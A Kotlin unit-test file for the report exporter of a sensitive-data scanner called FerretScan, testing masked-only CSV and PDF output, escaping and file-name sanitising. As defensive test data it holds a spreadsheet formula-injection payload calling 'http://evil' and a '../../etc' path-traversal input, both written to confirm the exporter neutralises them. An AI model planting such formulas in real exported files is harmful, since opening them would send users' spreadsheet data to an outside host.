// Copyright Amazon.com, Inc. or its affiliates. All Rights Reserved.
// SPDX-License-Identifier: Apache-2.0

package com.awslabs.ferretscan

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

/**
 * Pure-logic tests for the report formatter. The single most important guarantee is
 * the MASKED-ONLY invariant (SPEC §7): a raw value present on a finding must NEVER
 * appear in any exported artifact. The CSV column/order/escaping and the PDF model
 * shape mirror iOS `ReportGenerator`.
 */
class ReportBuilderTest {

    private fun flat(
        fileName: String,
        type: String,
        conf: Confidence,
        score: Int,
        line: Int,
        masked: String,
        raw: String = "",
        verdict: String = "uncertain",
        validator: String = type.lowercase(),
        filePath: String = "/x/$fileName",
    ) = FlatFinding(
        finding = Finding(
            type = type, validator = validator, confidence = conf, confidenceScore = score,
            line = line, masked = masked, matchText = raw, rationale = "some rationale",
            verdict = verdict, contextBefore = raw, contextAfter = raw,
        ),
        filePath = filePath, fileName = fileName, fileExt = "." + fileName.substringAfterLast('.', ""),
    )

    private fun summary(folder: String = "photos", files: Int = 3, findings: Int = 2, hitFiles: Int = 2, high: Int = 1) =
        ReportBuilder.Summary(
            folderName = folder, filesScanned = files, totalFindings = findings,
            filesWithFindings = hitFiles, highRisk = high,
            // These tests pin the masked-only invariant and the column/line shapes, which
            // are level-independent. EVERYTHING keeps the report wording unqualified so a
            // change to the clean-claim rules shows up in the tests that own it.
            sensitivity = FindingSensitivity.EVERYTHING,
        )

    // --- Masked-only invariant ---

    @Test
    fun csvNeverContainsRawValueOrContext() {
        val secret = "123-45-6789"
        val rows = listOf(flat("ssn.txt", "SSN", Confidence.HIGH, 95, 3, masked = "•••-••-••••", raw = secret))
        val csv = ReportBuilder.csv(rows)
        assertFalse("raw value leaked into CSV", csv.contains(secret))
        assertTrue("masked value missing from CSV", csv.contains("•••-••-••••"))
    }

    @Test
    fun pdfNeverContainsRawValueOrContext() {
        val secret = "AKIAIOSFODNN7EXAMPLE"
        val rows = listOf(flat("app.go", "SECRETS", Confidence.HIGH, 99, 7, masked = "AKIA••••••••", raw = secret))
        val model = ReportBuilder.pdf(summary(), rows, "Jul 20, 2026, 3:45 PM")
        val allText = buildString {
            append(model.title).append(model.folderName).append(model.dateLine).append(model.summaryLine)
            model.groups.forEach { g -> append(g.fileName); g.findings.forEach { append(ReportBuilder.pdfFindingLine(it)) } }
        }
        assertFalse("raw value leaked into PDF model", allText.contains(secret))
        assertTrue(allText.contains("AKIA••••••••"))
    }

    // --- CSV format ---

    @Test
    fun csvHeaderMatchesIos() {
        val csv = ReportBuilder.csv(emptyList())
        assertEquals(
            "File,Finding Type,Confidence,Score,Line,Masked Value,Detector,Assessment",
            csv.lineSequence().first(),
        )
    }

    @Test
    fun csvRowHasEightQuotedAndBareColumns() {
        val rows = listOf(flat("a.txt", "EMAIL", Confidence.MEDIUM, 70, 2, masked = "a•••@x.com", verdict = "likely_real"))
        val row = ReportBuilder.csv(rows).lineSequence().drop(1).first()
        // Score + Line are bare numerics; the rest are quoted.
        assertEquals(
            "\"a.txt\",\"Email Address\",\"Medium\",70,2,\"a•••@x.com\",\"email\",\"Likely real\"",
            row,
        )
    }

    @Test
    fun csvEscapesEmbeddedQuotes() {
        val rows = listOf(flat("wei\"rd.txt", "EMAIL", Confidence.LOW, 10, 1, masked = "x"))
        val row = ReportBuilder.csv(rows).lineSequence().drop(1).first()
        assertTrue(row.startsWith("\"wei\"\"rd.txt\","))
    }

    @Test
    fun csvOrdersByFileNameCaseInsensitive() {
        val rows = listOf(
            flat("Zebra.txt", "EMAIL", Confidence.LOW, 10, 1, masked = "z"),
            flat("apple.txt", "EMAIL", Confidence.LOW, 10, 1, masked = "a"),
        )
        val names = ReportBuilder.csv(rows).lineSequence().drop(1).filter { it.isNotBlank() }
            .map { it.substringAfter("\"").substringBefore("\"") }.toList()
        assertEquals(listOf("apple.txt", "Zebra.txt"), names)
    }

    @Test
    fun csvNeutralizesFormulaInjection() {
        // A scanned file whose name is a spreadsheet formula must be exported as
        // literal text (leading apostrophe), not something a spreadsheet evaluates.
        val evil = "=HYPERLINK(\"http://evil\"&A2)"
        val rows = listOf(flat("$evil.txt", "EMAIL", Confidence.LOW, 10, 1, masked = "x"))
        val row = ReportBuilder.csv(rows).lineSequence().drop(1).first()
        // Guarded: cell starts with a quote then an apostrophe, not a bare '='.
        assertTrue("formula cell not neutralized: $row", row.startsWith("\"'=HYPERLINK"))
        assertFalse(row.startsWith("\"=HYPERLINK"))
    }

    @Test
    fun csvGuardsAllTriggerPrefixes() {
        for (prefix in listOf("=", "+", "-", "@")) {
            val rows = listOf(flat("${prefix}danger.txt", "EMAIL", Confidence.LOW, 10, 1, masked = "x"))
            val row = ReportBuilder.csv(rows).lineSequence().drop(1).first()
            assertTrue("prefix '$prefix' not guarded: $row", row.startsWith("\"'$prefix"))
        }
    }

    @Test
    fun csvUsesUncertainWhenAssessmentBlank() {
        // A verdict string the model doesn't recognize maps to itself via verdictLabel,
        // but an EMPTY verdict must become "Uncertain" (matching iOS default).
        val rows = listOf(flat("a.txt", "EMAIL", Confidence.LOW, 10, 1, masked = "x", verdict = ""))
        assertTrue(ReportBuilder.csv(rows).contains(",\"Uncertain\""))
    }

    // --- PDF model ---

    @Test
    fun pdfSummaryLineMatchesIos() {
        val model = ReportBuilder.pdf(summary(folder = "photos", files = 3, findings = 2, hitFiles = 2, high = 1),
            listOf(flat("a.txt", "SSN", Confidence.HIGH, 95, 1, masked = "x")), "D")
        assertEquals("3 files scanned · 2 findings in 2 files · 1 high-risk", model.summaryLine)
        assertEquals("Folder: photos", model.folderName.let { "Folder: $it" })
        assertEquals("Date: D", model.dateLine)
    }

    @Test
    fun pdfGroupsByFileSortedByName() {
        val rows = listOf(
            flat("Zed.txt", "SSN", Confidence.HIGH, 95, 1, masked = "x", filePath = "/x/Zed.txt"),
            flat("Ada.txt", "EMAIL", Confidence.LOW, 10, 2, masked = "y", filePath = "/x/Ada.txt"),
            flat("Ada.txt", "PHONE", Confidence.LOW, 10, 3, masked = "z", filePath = "/x/Ada.txt"),
        )
        val model = ReportBuilder.pdf(summary(), rows, "D")
        assertEquals(listOf("Ada.txt", "Zed.txt"), model.groups.map { it.fileName })
        assertEquals(2, model.groups.first().findings.size)  // Ada.txt has two
        assertNull(model.emptyMessage)
    }

    @Test
    fun pdfEmptyWhenNoFindings() {
        val model = ReportBuilder.pdf(summary(findings = 0, hitFiles = 0, high = 0), emptyList(), "D")
        assertTrue(model.groups.isEmpty())
        assertEquals("No sensitive data found.", model.emptyMessage)
    }

    @Test
    fun pdfFindingLineMatchesIosShape() {
        val r = ReportBuilder.Row("f", "Social Security Number", "High", 95, 12, "•••-••-••••", "ssn", "Likely real")
        assertEquals("Social Security Number  ·  High  ·  Line 12  ·  •••-••-••••", ReportBuilder.pdfFindingLine(r))
    }

    // --- File naming ---

    @Test
    fun fileStemSanitizesAndCaps() {
        assertEquals("FerretScan-Report-my-Docs", ReportBuilder.fileStem("my Docs"))
        assertEquals("FerretScan-Report-a-b-c", ReportBuilder.fileStem("a/b\\c"))
        // Path traversal / control chars can't survive into the suggested name.
        assertFalse(ReportBuilder.fileStem("../../etc").contains("/"))
        // Blank folder falls back to a stable stem.
        assertEquals("FerretScan-Report-scan", ReportBuilder.fileStem("   "))
        // Long names are capped at 30 chars of folder portion.
        val long = "x".repeat(80)
        assertEquals("FerretScan-Report-" + "x".repeat(30), ReportBuilder.fileStem(long))
    }
}
